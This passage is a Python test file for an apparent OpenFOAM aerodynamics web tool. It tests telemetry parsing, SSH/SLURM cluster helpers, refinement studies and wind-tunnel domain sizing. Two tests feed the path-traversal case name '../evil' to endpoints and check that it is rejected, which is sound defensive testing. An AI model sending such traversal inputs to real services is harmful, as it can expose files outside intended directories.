        fmm = case_dir / "postProcessing" / "fieldMinMax" / "400"
        fmm.mkdir(parents=True)
        (fmm / "fieldMinMax.dat").write_text(
            "# Field minima and maxima\n"
            "# Time field min location(min) processor max location(max) processor\n"
            "400 yPlus 0.0 (0.02 0.23 -0.68) 0 242.0 (1.0 0.2 -0.3) 0\n",
            encoding="utf-8",
        )
        (case_dir / "case_config.json").write_text(
            json.dumps({"layers": {"n_layers": 5}}), encoding="utf-8"
        )

        res = asyncio.run(api_telemetry_mesh(case_name))
        self.assertTrue(res["has_data"])
        self.assertAlmostEqual(res["field_min_max"]["yPlus"]["max"], 242.0)
        self.assertEqual(res["field_min_max"]["yPlus"]["location"], [1.0, 0.2, -0.3])

    def test_telemetry_mesh_yplus_miss(self):
        """A realised y+ far from target is reported as missed."""
        from rapidfoam.web.services.telemetry import _read_yplus_texts, _summarise_yplus
        data = _read_yplus_texts(["0\tgeometry\t1.0\t20.0\t9.0\n"])
        summary = _summarise_yplus(data, 100.0)
        self.assertTrue(summary["available"])
        self.assertEqual(summary["target"], 100.0)
        self.assertEqual(summary["missed"], ["geometry"])
        self.assertFalse(summary["patches"]["geometry"]["ok"])
        self.assertAlmostEqual(summary["patches"]["geometry"]["ratio"], 0.09)
        self.assertIn("missed", summary["note"])

    def test_telemetry_mesh_yplus_no_target(self):
        from rapidfoam.web.services.telemetry import _read_yplus_texts, _summarise_yplus
        summary = _summarise_yplus(_read_yplus_texts(["0\tbody\t1.0\t20.0\t9.0\n"]), None)
        self.assertTrue(summary["available"])
        self.assertIsNone(summary["target"])
        self.assertEqual(summary["missed"], [])
        self.assertIn("no y+ target", summary["note"])

    def test_telemetry_mesh_invalid_and_missing(self):
        """Invalid case names are rejected; absent logs report no data."""
        with self.assertRaises(HTTPException) as ctx:
            asyncio.run(api_telemetry_mesh("../evil"))
        self.assertEqual(ctx.exception.status_code, 400)
        res = asyncio.run(api_telemetry_mesh("test_case_mesh_absent"))
        self.assertFalse(res["has_data"])

    def test_telemetry_surface_integrity(self):
        """Surface endpoint parses surfaceCheck and reports a verdict."""
        case_name = "test_case_surface_quality"
        case_dir = Path(f"cases/{case_name}")
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "log.surfaceCheck").write_text(
            "Statistics:\n"
            "Triangles    : 21000\n"
            "Vertices     : 10600\n"
            "Surface has no illegal triangles.\n"
            "Surface is not closed since not all edges connected to two faces:\n"
            "    connected to one face : 420\n"
            "    connected to >2 faces : 0\n"
            "Number of unconnected parts : 1\n"
            "Number of zones (connected area with consistent normal) : 1\n"
            "Checking self-intersection.\n"
            "Surface is not self-intersecting\n"
            "End\n",
            encoding="utf-8",
        )
        (case_dir / "case_config.json").write_text(
            json.dumps({"symmetry_plane": 0.0}), encoding="utf-8"
        )

        res = asyncio.run(api_telemetry_surface(case_name))
        self.assertTrue(res["has_data"])
        self.assertTrue(res["ok"])  # symmetry half model is exempt from closure
        self.assertTrue(res["has_symmetry"])
        self.assertIs(res["closed"], False)
        self.assertEqual(res["stats"]["triangles"], 21000)
        self.assertIs(res["stats"]["self_intersecting"], False)

    def test_telemetry_surface_open_full_model_is_bad(self):
        """An open surface without a symmetry plane is a hard defect."""
        case_name = "test_case_surface_open"
        case_dir = Path(f"cases/{case_name}")
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "log.surfaceCheck").write_text(
            "Surface is not closed since not all edges connected to two faces:\n"
            "    connected to one face : 12\n"
            "    connected to >2 faces : 0\n",
            encoding="utf-8",
        )
        res = asyncio.run(api_telemetry_surface(case_name))
        self.assertTrue(res["has_data"])
        self.assertFalse(res["ok"])
        self.assertEqual(res["verdict"], "bad")

    def test_telemetry_surface_invalid_and_missing(self):
        with self.assertRaises(HTTPException) as ctx:
            asyncio.run(api_telemetry_surface("../evil"))
        self.assertEqual(ctx.exception.status_code, 400)
        res = asyncio.run(api_telemetry_surface("test_case_surface_absent"))
        self.assertFalse(res["has_data"])

    def test_remote_forces_use_the_cluster_case_config(self):
        """Reference values, STLs and vehicle data come from the bundled case_config.json, not the defaults."""
        from rapidfoam.web.routers import telemetry as router

        name = "remote_case_reference"
        header = "# Time total_x total_y total_z pressure_x pressure_y pressure_z viscous_x viscous_y viscous_z\n"
        bundle = {
            f"cases/{name}/case_config.json": json.dumps({
                "case_name": name, "stl_files": ["wing.stl"], "fluid": {"rho": 1.2},
                "flow": {"velocity": 20.0, "direction": "-z"},
                "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
                "force_refs": {"Aref": 0.5, "lRef": 1.5, "CofR": [0.0, 0.1, 0.2]},
                "vehicle": {"wheelbase": 1.55, "front_weight_pct": 47.0},
            }),
            f"cases/{name}/postProcessing/forces/0/force.dat":
                header + "".join(f"{i} 0 -30 -10 0 -30 -10 0 0 0\n" for i in range(1, 31)),
        }

        async def fake_bundle(_name):
            return bundle

        with patch.object(router, "should_read_remote", return_value=True), \
                patch.object(router, "_read_remote_telemetry", side_effect=fake_bundle):
            # Every argument is given: the Query defaults only exist when FastAPI calls the route.
            res = asyncio.run(router.api_telemetry_forces(
                name, max_points=0, aref=None, lref=None, rho=None, velocity=None, cofr=None))
        self.assertTrue(res["has_data"])
        ref = res["reference"]
        self.assertEqual((ref["rho"], ref["velocity"], ref["Aref"], ref["lRef"]), (1.2, 20.0, 0.5, 1.5))
        self.assertEqual(ref["CofR"], [0.0, 0.1, 0.2])
        self.assertEqual(res["stl_files"], ["wing.stl"])
        self.assertEqual(res["vehicle"], {"wheelbase": 1.55, "front_weight_pct": 47.0})

    def test_remote_telemetry_bundle_includes_surfacecheck(self):
        """The shared remote bundle must fetch log.surfaceCheck (surface panel)."""
        from rapidfoam.web.services import telemetry as svc

        captured: dict = {}

        def fake_bundle(specs, report=None, timeout=None):
            captured["specs"] = list(specs)
            return {}

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "read_remote_bundle", side_effect=fake_bundle):
            svc.clear_remote_telemetry_cache()
            asyncio.run(svc._read_remote_telemetry("remote_case_surface"))

        patterns = [spec[0] for spec in captured["specs"]]
        self.assertTrue(any("log.surfaceCheck" in p for p in patterns), patterns)

    def test_remote_telemetry_bundle_includes_layering_log(self):
        """The remote bundle must glob log.snappyHexMesh* so two-pass cases fetch
        log.snappyHexMesh.layering (layer coverage would otherwise be blank)."""
        import fnmatch

        from rapidfoam.web.services import telemetry as svc

        captured: dict = {}

        def fake_bundle(specs, report=None, timeout=None):
            captured["specs"] = list(specs)
            return {}

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "read_remote_bundle", side_effect=fake_bundle):
            svc.clear_remote_telemetry_cache()
            asyncio.run(svc._read_remote_telemetry("remote_case_layering"))

        patterns = [spec[0] for spec in captured["specs"]]
        self.assertTrue(
            any(fnmatch.fnmatch("log.snappyHexMesh.layering", Path(p).name) for p in patterns),
            patterns,
        )

    def test_remote_bundle_reports_failure_reason(self):
        """A failing remote bundle read records a diagnostic instead of silence."""
        from rapidfoam.web.services import telemetry as svc

        def fake_bundle(specs, report=None, timeout=30.0):
            if report is not None:
                report.update({"ok": False, "reason": "remote repo not found"})
            return {}

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "read_remote_bundle", side_effect=fake_bundle):
            svc.clear_remote_telemetry_cache()
            svc.clear_remote_telemetry_cache()
            asyncio.run(svc._read_remote_telemetry("remote_case_badrepo"))
            status = svc.remote_telemetry_status("remote_case_badrepo")
        self.assertFalse(status.get("ok"))
        self.assertEqual(status.get("reason"), "remote repo not found")

    def test_remote_telemetry_single_flight(self):
        """Concurrent endpoints must share one remote read, not issue their own."""
        import time as _time

        from rapidfoam.web.services import telemetry as svc

        calls = {"n": 0}

        def fake_bundle(specs, report=None, timeout=10.0):
            calls["n"] += 1
            _time.sleep(0.15)  # simulate SSH latency
            if report is not None:
                report.update({"ok": True, "files": 0})
            return {}

        async def run_two():
            return await asyncio.gather(
                svc._read_remote_telemetry("remote_single_flight"),
                svc._read_remote_telemetry("remote_single_flight"),
                svc._read_remote_telemetry("remote_single_flight"),
            )

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "read_remote_bundle", side_effect=fake_bundle):
            svc.clear_remote_telemetry_cache()
            asyncio.run(run_two())

        self.assertEqual(calls["n"], 1)

    def test_remote_forces_use_bundled_case_config_for_axes(self):
        """Axis mapping for a cluster-only case must come from the bundled
        case_config.json, not hard-coded defaults."""
        from rapidfoam.web.services import telemetry as svc

        case_name = "remote_axes_case"
        # Full car (no symmetry face): without domain_faces the generator, and so
        # has_symmetry, treat the case as a half model and double the forces.
        cfg = {"outputs": {"drag_axis": "+x", "downforce_axis": "-z"},
               "domain_faces": {"-y": "farField", "+y": "farField", "-z": "ground",
                                "+z": "farField", "-x": "inlet", "+x": "outlet"}}
        force_lines = ["# Time total(fx fy fz) pressure(fx fy fz) viscous(fx fy fz)\n"]
        for i in range(1, 40):
            force_lines.append(f"{i} (10.0 0.0 -5.0) (0 0 0) (0 0 0)\n")
        bundle = {
            f"cases/{case_name}/postProcessing/forces/0/force.dat": "".join(force_lines),
            f"cases/{case_name}/case_config.json": json.dumps(cfg),
        }

        def fake_bundle(specs, report=None, timeout=30.0):
            if report is not None:
                report.update({"ok": True, "files": len(bundle)})
            return dict(bundle)

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "read_remote_bundle", side_effect=fake_bundle):
            svc.clear_remote_telemetry_cache()
            res = asyncio.run(api_telemetry_forces(case_name))

        self.assertTrue(res["has_data"])
        # drag = +fx = 10.0 (not the -z default), downforce = -fz = 5.0
        self.assertEqual(res["drag_axis"], "+x")
        self.assertEqual(res["downforce_axis"], "-z")
        self.assertAlmostEqual(res["drag_avg"], 10.0, places=1)
        self.assertAlmostEqual(res["downforce_avg"], 5.0, places=1)

    def test_remote_mesh_sees_refinement_cap_and_first_layer_summary(self):
        """A cluster-only case: the cap line is mid-log (outside the 600-line tail), so it
        comes from the bundle's whole-log grep; coverage comes from first_layer.json and
        the large layer fields are not fetched."""
        from rapidfoam.web.services import telemetry as svc
        from rapidfoam.web.ssh_client import REFINEMENT_CAP_SUFFIX

        case_name = "remote_mesh_capped_case"
        snappy = f"cases/{case_name}/log.snappyHexMesh"
        coverage = {"available": True, "patches": {}, "note": "first-layer coverage 97%",
                    "body": {"faces": 100, "layered": 97, "coverage": 0.97, "histogram": {"0": 3, "20": 97}}}
        bundle = {
            f"cases/{case_name}/log.checkMesh": "    cells: 40061489\nMesh OK.\n\nEnd\n",
            # The tail: layer table only, no cap line.
            snappy: "Layer mesh : cells:40061489  faces:121149654\n",
            snappy + REFINEMENT_CAP_SUFFIX: "No cells marked for refinement since reached limit 32000000.",
            f"cases/{case_name}/meshDiagnostics/first_layer.json":
                json.dumps({"schema": 1, "source_files": 32, "coverage": coverage}),
        }
        captured: dict = {"specs": []}

        def fake_bundle(specs, report=None, timeout=30.0):
            captured["specs"].append(list(specs))
            if report is not None:
                report.update({"ok": True, "files": len(bundle)})
            return dict(bundle)

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "read_remote_bundle", side_effect=fake_bundle):
            svc.clear_remote_telemetry_cache()
            res = asyncio.run(api_telemetry_mesh(case_name))

        self.assertTrue(res["refinement_cap"]["reached"])
        self.assertEqual(res["refinement_cap"]["limit"], 32000000)
        self.assertFalse(res["ok"])
        self.assertEqual(res["first_layer"]["source"], "summary")
        self.assertEqual(res["first_layer"]["body"]["histogram"], {0: 3, 20: 97})
        # One bundle read; the layer fields (size probe / base64) were never requested.
        self.assertEqual(len(captured["specs"]), 1)
        self.assertIn((f"cases/{case_name}/log.snappyHexMesh*", None, "refinement_cap"), captured["specs"][0])
        self.assertFalse(any(len(s) > 2 and s[2] in ("size", "base64") for s in captured["specs"][0]))

    def test_read_remote_bundle_quotes_a_repo_path_with_an_apostrophe(self):
        # Regression: the "no such repo" message put the raw path inside single quotes, so an
        # apostrophe in it broke the whole command.
        import shlex

        c = ClusterSSHClient()
        c.remote_repo_path = "/home/me/it's here"
        captured = []

        def mock_run(cmd, timeout=30.0):
            captured.append(cmd)
            return (0, f"{FILE_BEGIN}cases/x/a\n1\n{FILE_END}\n", "")

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(c, "run_command", side_effect=mock_run):
                c.read_remote_bundle([("cases/x/a", None)])
        prelude = captured[0].split("for f in")[0]
        self.assertEqual(shlex.split(prelude).count("/home/me/it's here"), 2)

    def test_restarted_solver_info_replaces_the_rows_it_reran(self):
        # Regression: only the first file of a restarted run trimmed earlier rows, so the
        # abandoned iterations 51-100 stayed after a restart at 50 that reached 70.
        from rapidfoam.web.services.telemetry import parse_solver_info_text

        def segment(first, last, value):
            return "# Solver information\n# Time Ux_initial\n" + "".join(
                f"{t} {value}\n" for t in range(first, last + 1))

        rows = parse_solver_info_text(segment(1, 100, 0.1) + segment(51, 70, 0.2))
        self.assertEqual(sorted(rows), [float(t) for t in range(1, 71)])
        self.assertEqual((rows[50.0]["Ux_initial"], rows[51.0]["Ux_initial"]), (0.1, 0.2))

    def test_read_remote_bundle_refinement_cap_mode_greps_the_whole_log(self):
        c = ClusterSSHClient()
        c.remote_repo_path = "/repo"
        captured = []
        line = "No cells marked for refinement since reached limit 32000000."

        def mock_run(cmd, timeout=30.0):
            captured.append(cmd)
            return (0, f"{FILE_BEGIN}cases/x/log.snappyHexMesh::refinement_cap\n{line}\n{FILE_END}\n"
                       f"{FILE_BEGIN}cases/x/log.snappyHexMesh\ntail text\n{FILE_END}\n", "")

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(c, "run_command", side_effect=mock_run):
                res = c.read_remote_bundle([
                    ("cases/x/log.snappyHexMesh*", 600),
                    ("cases/x/log.snappyHexMesh*", None, "refinement_cap"),
                ])
        self.assertIn('grep -F "No cells marked for refinement since reached limit" "$f"', captured[0])
        self.assertIn('%s::refinement_cap\\n', captured[0])
        # Both entries survive: the tail and the grep result have different keys.
        self.assertEqual(res["cases/x/log.snappyHexMesh"], "tail text")
        self.assertEqual(res["cases/x/log.snappyHexMesh::refinement_cap"], line)

    def test_telemetry_grid_endpoint(self):
        """The grid endpoint runs a study over <base>_fast/_standard/_fine."""
        import json as _json
        base = "gridcase"
        for fid, cd, cl, cells in (
            ("fast", 0.312, 1.44, 4_000_000),
            ("standard", 0.301, 1.40, 9_000_000),
            ("fine", 0.297, 1.39, 20_000_000),
        ):
            coeff = Path(f"cases/{base}_{fid}/postProcessing/forceCoeffs/0")
            coeff.mkdir(parents=True, exist_ok=True)
            self.addCleanup(lambda p=Path(f"cases/{base}_{fid}"): shutil.rmtree(p, ignore_errors=True))
            coeff.joinpath("coefficient.dat").write_text(
                "# Time Cd Cl\n" + "".join(f"{i} {cd} {cl}\n" for i in range(1, 30))
            )
            (Path(f"cases/{base}_{fid}") / "case_config.json").write_text(_json.dumps({
                "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
                "mesh_params": {"block_cells": [max(1, cells // 100000), 100, 10]},
            }))
        res = asyncio.run(api_telemetry_grid(base))
        self.assertEqual(res["verdict"], "grid-independent")
        self.assertIn("richardson", res)

    def test_grid_endpoint_reads_cluster_only_study(self):
        """A refinement study that exists only on the cluster is staged from the
        shared remote bundle and analysed, with no local download needed."""
        from rapidfoam.web.services import telemetry as svc

        cds = {"rc_cpl20": 0.312, "rc_cpl30": 0.301, "rc_cpl45": 0.297}
        cls = {"rc_cpl20": 1.44, "rc_cpl30": 1.40, "rc_cpl45": 1.39}
        remote_cases = [{"name": name} for name in cds]

        def fake_bundle(specs, report=None, timeout=30.0):
            name = specs[0][0].split("/")[1]
            coeff = "# Time Cd Cl\n" + "".join(
                f"{i} {cds[name]} {cls[name]}\n" for i in range(1, 30)
            )
            cfg = json.dumps({
                "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
                "mesh_params": {"block_cells": [20, 100, 10]},
                "layers": {"y_plus_target": 30, "n_layers": 8},
                "solver": {"end_time": 1500},
            })
            if report is not None:
                report.update({"ok": True, "files": 3})
            return {
                f"cases/{name}/postProcessing/forceCoeffs/0/coefficient.dat": coeff,
                f"cases/{name}/case_config.json": cfg,
                f"cases/{name}/log.checkMesh": "Mesh stats\n    cells:      7000000\n",
            }

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "list_remote_cases_detailed", return_value=remote_cases), \
                patch.object(ssh_client, "read_remote_bundle", side_effect=fake_bundle):
            svc.clear_remote_telemetry_cache()
            res = asyncio.run(api_telemetry_grid("rc"))

        self.assertEqual(res["mode"], "refinement")
        self.assertTrue(res["available"])
        self.assertEqual(res["verdict"], "grid-independent")
        self.assertIn("cpl20", res["per_fidelity"])
        self.assertTrue(res["pinned_consistent"])
        # The staged log.checkMesh supplies the realised cell count.
        self.assertEqual(res["per_fidelity"]["cpl20"]["mesh_cells"], 7_000_000)

    def test_refinement_study_endpoint(self):
        """The refinement-study endpoint writes 3 cpl-variant configs."""
        from rapidfoam.web.routers.case import api_case_refinement_study
        from rapidfoam.web.schemas import RefinementStudyRequest

        cfg = {
            "case_name": "studycase",
            "stl_files": ["geometry.stl"],
            "fidelity": "standard",
            "flow": {"velocity": 20.0, "direction": "-z", "ground_mode": "moving"},
            "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
        }
        for name in ("studycase", "studycase_cpl20", "studycase_cpl30", "studycase_cpl45"):
            self.addCleanup(lambda n=name: (Path("configs") / f"{n}.json").unlink(missing_ok=True))
        res = asyncio.run(api_case_refinement_study(
            RefinementStudyRequest(config=cfg, levels=[20, 30, 45], generate_locally=False)
        ))
        names = [v["case_name"] for v in res["variants"]]
        self.assertEqual(names, ["studycase_cpl20", "studycase_cpl30", "studycase_cpl45"])
        for name in names:
            self.assertTrue((Path("configs") / f"{name}.json").is_file())

    def test_refinement_study_passes_generate_remotely_when_uploading(self):
        """A submitted study must also generate remotely, or sbatch has nothing to run."""
        import rapidfoam.web.routers.case as case_router
        from rapidfoam.web.schemas import RefinementStudyRequest

        cfg = {
            "case_name": "studycase2",
            "stl_files": ["geometry.stl"],
            "fidelity": "standard",
            "flow": {"velocity": 20.0, "direction": "-z", "ground_mode": "moving"},
            "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
        }
        for name in ("studycase2", "studycase2_cpl20", "studycase2_cpl30", "studycase2_cpl45"):
            self.addCleanup(lambda n=name: (Path("configs") / f"{n}.json").unlink(missing_ok=True))

        captured = []

        async def fake_generate(req):
            captured.append(req)
            return {"success": True}

        original = case_router.api_case_generate_and_submit
        case_router.api_case_generate_and_submit = fake_generate
        try:
            asyncio.run(case_router.api_case_refinement_study(
                RefinementStudyRequest(
                    config=cfg, levels=[20, 30, 45],
                    generate_locally=False, upload_to_cluster=True, submit_slurm=True,
                )
            ))
        finally:
            case_router.api_case_generate_and_submit = original

        self.assertEqual(len(captured), 3)
        for req in captured:
            self.assertTrue(req.upload_to_cluster)
            self.assertTrue(req.submit_slurm)
            self.assertTrue(req.generate_remotely, "remote setup must run before sbatch")

    def test_telemetry_residuals_alignment(self):
        """Test telemetry residuals alignment where variable arrays have equal length."""
        case_name = "test_case_residuals"
        case_dir = Path(f"cases/{case_name}")
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        log_lines = []
        for it in range(1, 15):
            log_lines.append(f"Time = {it}\n")
            log_lines.append("Solving for Ux, Initial residual = 0.05, Final residual = 0.001, No Iterations 5\n")
            log_lines.append("Solving for Uy, Initial residual = 0.04, Final residual = 0.001, No Iterations 5\n")
            log_lines.append("Solving for Uz, Initial residual = 0.03, Final residual = 0.001, No Iterations 5\n")
            # Multiple p correctors
            log_lines.append("Solving for p, Initial residual = 0.02, Final residual = 0.001, No Iterations 10\n")
            log_lines.append("Solving for p, Initial residual = 0.005, Final residual = 0.0001, No Iterations 10\n")
            log_lines.append("Solving for k, Initial residual = 0.01, Final residual = 0.0005, No Iterations 3\n")
            log_lines.append("Solving for omega, Initial residual = 0.008, Final residual = 0.0002, No Iterations 3\n")
        (case_dir / "log.simpleFoam").write_text("".join(log_lines))

        res = asyncio.run(api_telemetry_residuals(case_name))
        self.assertTrue(res["has_data"])
        n_iters = len(res["iterations"])
        self.assertEqual(n_iters, 14)
        for var, series in res["residuals"].items():
            self.assertEqual(len(series), n_iters, f"Residuals for {var} must match iteration count")
        # Ensure initial residual for p was captured (0.02), not the second corrector (0.005)
        self.assertAlmostEqual(res["residuals"]["p"][0], 0.02)

    def test_telemetry_residuals_solver_info(self):
        """Test telemetry residuals reading from postProcessing/residuals/0/solverInfo.dat."""
        case_name = "test_case_solver_info"
        case_dir = Path(f"cases/{case_name}")
        res_dir = case_dir / "postProcessing" / "residuals" / "0"
        res_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        header = "# Time\tUx_initial\tUy_initial\tUz_initial\tp_initial\tk_initial\tomega_initial\n"
        lines = [header]
        for it in range(1, 21):
            lines.append(f"{it}\t{0.01/it}\t{0.02/it}\t{0.03/it}\t{1.0/it}\t{0.5/it}\t{0.001/it}\n")
        (res_dir / "solverInfo.dat").write_text("".join(lines))

        res = asyncio.run(api_telemetry_residuals(case_name))
        self.assertTrue(res["has_data"])
        self.assertEqual(res["total_iterations"], 20)
        self.assertEqual(res["latest_iteration"], 20)
        self.assertAlmostEqual(res["residuals"]["p"][0], 1.0)
        self.assertAlmostEqual(res["residuals"]["Ux"][0], 0.01)
        self.assertAlmostEqual(res["residuals"]["omega"][0], 0.001)

    def test_telemetry_residuals_keep_the_name_of_the_solved_variable(self):
        """Regression: epsilon and nuTilda residuals were returned as omega."""
        case_name = "test_case_epsilon_residuals"
        case_dir = Path(f"cases/{case_name}")
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "log.simpleFoam").write_text("".join(
            f"Time = {it}\nSolving for epsilon, Initial residual = 0.05, Final residual = 0.001, No Iterations 5\n"
            for it in range(1, 4)))
        residuals = asyncio.run(api_telemetry_residuals(case_name))["residuals"]
        self.assertEqual(residuals["epsilon"], [0.05] * 3)
        self.assertNotIn("omega", residuals)

    def test_ssh_client_parse_squeue(self):
        """Test SLURM squeue parsing logic."""
        c = ClusterSSHClient()
        mock_squeue_output = (
            "1234567|aero_sim|cpu|RUNNING|00:15:22|08:00:00|1|None\n"
            "1234568|Wing_V2|cpu|PENDING|00:00:00|04:00:00|1|Priority\n"
        )
        with patch.object(c, "run_command", return_value=(0, mock_squeue_output, "")):
            jobs = c.get_slurm_queue("testuser")
            self.assertEqual(len(jobs), 2)
            self.assertEqual(jobs[0]["job_id"], "1234567")
            self.assertEqual(jobs[0]["name"], "aero_sim")
            self.assertEqual(jobs[0]["state"], "RUNNING")
            self.assertEqual(jobs[1]["state"], "PENDING")

    def test_ssh_client_submit_job(self):
        """Test SLURM sbatch submission parsing."""
        c = ClusterSSHClient()
        c.remote_repo_path = "/work/home/testuser/repo"
        mock_sbatch_out = "Submitted batch job 987654\n"
        with patch.object(c, "run_command", return_value=(0, mock_sbatch_out, "")):
            res = c.submit_job("case_test")
            self.assertTrue(res["success"])
            self.assertEqual(res["job_id"], "987654")

    def test_geometry_domain_box(self):
        """Test computing wind tunnel domain box from geometry bounds."""
        req = DomainBoxRequest(
            config={
                "flow": {"velocity": 16.67, "direction": "-z", "ground_mode": "moving"},
                "fidelity": "standard",
                "symmetry_plane": -0.1185,
                "ground_clearance": 0.035,
            },
            bounds={"min": [-0.7, 0.035, -1.8], "max": [0.7, 1.1, 1.2]},
        )
        res = asyncio.run(api_geometry_domain_box(req))
        self.assertIn("domain_box", res)
        self.assertIn("min", res["domain_box"])
        self.assertIn("max", res["domain_box"])
        self.assertEqual(len(res["domain_box"]["min"]), 3)
        self.assertEqual(len(res["domain_box"]["max"]), 3)

    def test_domain_box_analyses_each_stl_version_once(self):
        # Regression: every domain-box request re-analysed every configured STL inside the event loop
        # (minutes for the DrivAer files), freezing the Studio on each geometry or config change.
        # The full analysis now runs only for the options that read its statistics, so ask for one.
        from rapidfoam.geometry.stl import stl_analyze_full as real_analyze
        from rapidfoam.web.routers import case as case_router

        _, lib = self._library()
        self._plate_stl(lib / "car.stl")
        p = patch.object(case_router, "PROJECT_ROOT", lib.parent)
        p.start()
        self.addCleanup(p.stop)
        req = DomainBoxRequest(config={"flow": {"velocity": 20.0, "direction": "-z", "ground_mode": "moving"},
                                       "stl_files": ["car.stl"], "mesh_params": {"auto_size": True}})
        from rapidfoam.web.services.geometry import wait_for_background_measurements

        with patch.object(case_router, "stl_analyze_full", side_effect=real_analyze) as spy:
            asyncio.run(api_geometry_domain_box(req))
            wait_for_background_measurements()  # the blockage readout is measured in the background
            first = asyncio.run(api_geometry_domain_box(req))
            second = asyncio.run(api_geometry_domain_box(req))
        self.assertEqual(spy.call_count, 1)
        self.assertEqual(first, second)  # shared cached statistics are not accumulated into
        for got, want in zip(first["bounds"]["max"], [2.0, 0.5, 2.0]):
            self.assertAlmostEqual(got, want, places=6)

    def test_per_surface_preview_uses_the_combined_length(self):
        """Regression: the base cell came from the longest single STL, not from all STLs together."""
        from rapidfoam.casegen.builder import build_case_from_dict
        from rapidfoam.geometry.stl import write_stl
        from rapidfoam.web.routers import case as case_router

        _, lib = self._library()
        for name, z in (("front", 0.0), ("rear", 9.0)):  # 1 m parts, 10 m together
            step = 0.05
            write_stl(lib / f"{name}.stl", name, [
                ((0, 1, 0), (0, 0.1, z + i * step), (step, 0.1, z + i * step), (0, 0.1 + step, z + (i + 1) * step))
                for i in range(20)])
        p = patch.object(case_router, "PROJECT_ROOT", lib.parent)
        p.start()
        self.addCleanup(p.stop)
        cfg = {"case_name": "combined_length", "stl_files": ["front.stl", "rear.stl"], "fidelity": "fast",
               "flow": {"velocity": 20.0, "direction": "-z", "ground_mode": "moving"},
               "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
               "mesh_params": {"auto_size": True, "surface_level": [1, 1], "edge_level": 1, "max_surface_level": 12}}
        preview = asyncio.run(api_geometry_domain_box(DomainBoxRequest(config=cfg)))["per_surface"]
        case = build_case_from_dict(cfg, lib.parent, reporter=lambda _: None)
        built = json.loads((case / "case_config.json").read_text(encoding="utf-8"))["mesh_params"]["surface_levels"]
        for stem in ("front", "rear"):
            self.assertEqual(preview[stem]["surface_level"], built[stem]["surface_level"])

    def test_domain_box_layers_follow_per_surface_auto_size(self):
        """Regression: the previewed layers ignored auto_size's per-surface levels; generation clamps by them."""
        from rapidfoam.casegen.builder import build_case_from_dict
        from rapidfoam.geometry.stl import write_stl
        from rapidfoam.web.routers import case as case_router

        _, lib = self._library()
        def strip(length, n, y):
            step = length / n
            return [((0, 1, 0), (0, y, i * step), (step, y, i * step), (0, y + step, (i + 1) * step))
                    for i in range(n)]
        write_stl(lib / "body.stl", "body", strip(3.0, 40, 0.1))
        write_stl(lib / "bracket.stl", "bracket", strip(0.3, 60, 0.5))
        p = patch.object(case_router, "PROJECT_ROOT", lib.parent)
        p.start()
        self.addCleanup(p.stop)
        cfg = {"case_name": "auto_size_preview", "stl_files": ["body.stl", "bracket.stl"],
               "flow": {"velocity": 20.0, "direction": "-z", "ground_mode": "moving"},
               "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
               "mesh_params": {"auto_size": True, "surface_level": [2, 3], "edge_level": 3},
               "mesh_regions": {"bracket": {"n_layers": 0}}}  # only the body's cells limit the layers
        preview = asyncio.run(api_geometry_domain_box(DomainBoxRequest(config=cfg)))["layer_preview"]
        case = build_case_from_dict(cfg, lib.parent, reporter=lambda _: None)
        built = json.loads((case / "case_config.json").read_text(encoding="utf-8"))["layers"]["_resolved"]
        self.assertLess(built["clamp_level"], preview["surface_level"][1], "the bracket is finer than the body")
        self.assertEqual(preview["clamp_level"], built["clamp_level"])
        self.assertAlmostEqual(preview["first_layer_thickness"], built["first_layer_thickness"], places=9)

    def test_ground_clearance_styles(self):
        """Test 2 + 1 ground clearance styles: None (touching CAD bottom), Relative, and Absolute."""
        bounds = {"min": [-0.7, 0.035, -1.8], "max": [0.7, 1.1, 1.2]}
        base_cfg = {
            "flow": {"velocity": 16.67, "direction": "-z", "ground_mode": "moving"},
            "fidelity": "standard",
            "symmetry_plane": -0.1185,
        }

        # Style 0 / None (Default): road touches lowest CAD vertex smin[1] = 0.035
        res_none = asyncio.run(api_geometry_domain_box(DomainBoxRequest(config=base_cfg, bounds=bounds)))
        self.assertAlmostEqual(res_none["domain_box"]["min"][1], 0.035)

        # Style 1: Relative ride height gap (0.020m below smin[1] -> 0.035 - 0.020 = 0.015)
        cfg_rel = dict(base_cfg, ground_clearance=0.020)
        res_rel = asyncio.run(api_geometry_domain_box(DomainBoxRequest(config=cfg_rel, bounds=bounds)))
        self.assertAlmostEqual(res_rel["domain_box"]["min"][1], 0.015)

        # Style 2: Absolute CAD ground plane (fixed at 0.0)
        cfg_abs = dict(base_cfg, ground_plane=0.0)
        res_abs = asyncio.run(api_geometry_domain_box(DomainBoxRequest(config=cfg_abs, bounds=bounds)))
        self.assertAlmostEqual(res_abs["domain_box"]["min"][1], 0.0)

